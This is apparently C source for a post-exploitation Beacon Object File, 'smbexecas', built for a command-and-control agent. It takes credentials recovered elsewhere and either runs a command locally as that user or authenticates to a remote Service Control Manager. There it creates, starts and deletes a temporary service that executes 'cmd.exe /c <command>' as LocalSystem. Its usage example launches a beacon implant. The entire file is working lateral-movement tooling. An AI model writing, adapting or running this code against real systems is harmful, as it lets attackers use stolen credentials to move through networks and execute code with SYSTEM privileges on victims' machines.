/*
 * bof-smbexecas <username> <password> <command> [target] [domain] [service]
 *
 * Run a command with credentials recovered elsewhere:
 *
 *   - no target (or "."): start <command> locally in that user's security
 *     context (CreateProcessWithLogonW, with LogonUser fallbacks for SYSTEM
 *     agents).  This is the example `smbexecas bob pass C:\Temp\beacon.exe`.
 *
 *   - target given: authenticate to the remote SCM as <username>/<password>
 *     and run <command> through a temporary service (`cmd.exe /c <command>`).
 *     The service itself runs as LocalSystem on the target, so this moves
 *     laterally with the supplied account rather than running the child as
 *     that account.
 *
 * The domain can be given explicitly or embedded in the username as
 * `DOMAIN\user` / `user@domain`.  The password is never printed.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "credhelpers.h"

static int is_local_target(const char *t)
{
    return !t || !t[0] || bof_stricmp(t, ".") == 0 ||
           bof_stricmp(t, "localhost") == 0;
}

void go(char *args, int alen)
{
    datap parser;
    char *userarg = "", *passarg = "", *command = "";
    char *target = "", *domainarg = "", *service = "";
    int ulen = 0, plen = 0, clen = 0, tlen = 0, dlen = 0, slen = 0;
    char user[256], domain[256], pass[256];
    char remote[MAX_PATH], binpath[1024];
    DWORD pid = 0;
    HANDLE tok = NULL;
    SC_HANDLE scm = NULL, svc = NULL;
    SERVICE_STATUS st;
    int local;

    BeaconDataParse(&parser, args, alen);
    userarg   = BeaconDataExtract(&parser, &ulen);
    passarg   = BeaconDataExtract(&parser, &plen);
    command   = BeaconDataExtract(&parser, &clen);
    target    = BeaconDataExtract(&parser, &tlen);
    domainarg = BeaconDataExtract(&parser, &dlen);
    service   = BeaconDataExtract(&parser, &slen);

    if (!userarg || !userarg[0] || !passarg || !passarg[0] ||
        !command || !command[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: smbexecas <username> <password> <command> "
                     "[target] [domain] [service]\n");
        return;
    }
    if (!target) target = "";
    if (!domainarg) domainarg = "";
    if (!service || !service[0]) service = "bofsmbexecas";

    bof_cred_split_user(userarg, user, sizeof(user), domain, sizeof(domain));
    if (domainarg[0])
        bof_strncpy(domain, domainarg, sizeof(domain));
    bof_strncpy(pass, passarg, sizeof(pass));

    local = is_local_target(target);

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ smbexecas ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] account: %s%s%s\n",
                 domain[0] ? domain : "", domain[0] ? "\\" : "", user);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target : %s\n",
                 local ? "local process" : target);

    if (local) {
        if (bof_cred_run_local(user, pass, domain, command, &pid) == 0) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] started PID %lu as %s%s%s\n",
                         (unsigned long)pid, domain[0] ? domain : "",
                         domain[0] ? "\\" : "", user);
            BeaconPrintf(CALLBACK_OUTPUT, "[*] command: %s\n", command);
        } else {
            bof_error_context("hint",
                              "the account needs the right to log on locally; "
                              "interactive logon is not available to service accounts");
        }
        bof_memzero(pass, sizeof(pass));
        return;
    }

    if (bof_cred_network_begin(user, pass, domain, &tok) != 0) {
        bof_error_win32("LogonUser(LOGON32_LOGON_NEW_CREDENTIALS)",
                        KERNEL32$GetLastError(),
                        "the supplied credentials were rejected");
        bof_error_context("account", user);
        bof_memzero(pass, sizeof(pass));
        return;
    }

    remote[0] = 0;
    bof_strncpy(remote, "\\\\", sizeof(remote));
    bof_strncat(remote, target, sizeof(remote) - bof_strlen(remote) - 1);

    scm = ADVAPI32$OpenSCManagerA(remote, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!scm) {
        bof_error_win32("OpenSCManager", KERNEL32$GetLastError(),
                        "the account cannot open the remote SCM "
                        "(administrative rights are required)");
        bof_error_context("target", remote);
        goto cleanup;
    }

    bof_strncpy(binpath, "cmd.exe /c ", sizeof(binpath));
    bof_strncat(binpath, command, sizeof(binpath) - bof_strlen(binpath) - 1);
    if (bof_strlen(binpath) > 500) {
        bof_error_text("command", "command line is too long for a service path");
        goto cleanup;
    }

    svc = ADVAPI32$CreateServiceA(scm, service, service, SERVICE_ALL_ACCESS,
                                  SERVICE_WIN32_OWN_PROCESS, SERVICE_DEMAND_START,
                                  SERVICE_ERROR_IGNORE, binpath,
                                  NULL, NULL, NULL, NULL, NULL);
    if (!svc) {
        bof_error_win32("CreateService", KERNEL32$GetLastError(),
                        "the account cannot create a service on the target");
        bof_error_context("service", service);
        goto cleanup;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[+] service '%s' created\n  %s\n",
                 service, binpath);

    bof_memzero(&st, sizeof(st));
    if (ADVAPI32$StartServiceA(svc, 0, NULL))
        BeaconPrintf(CALLBACK_OUTPUT, "[+] service started\n");
    else
        BeaconPrintf(CALLBACK_OUTPUT, "[*] StartService: %lu\n",
                     (unsigned long)KERNEL32$GetLastError());

    if (ADVAPI32$DeleteService(svc))
        BeaconPrintf(CALLBACK_OUTPUT, "[+] service deleted\n");
    else
        bof_error_win32("DeleteService", KERNEL32$GetLastError(),
                        "the temporary service could not be removed");

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] the service runs as LocalSystem; redirect command output "
                 "to a file to retrieve it\n");

cleanup:
    if (svc) ADVAPI32$CloseServiceHandle(svc);
    if (scm) ADVAPI32$CloseServiceHandle(scm);
    bof_cred_network_end(tok);
    bof_memzero(pass, sizeof(pass));
}
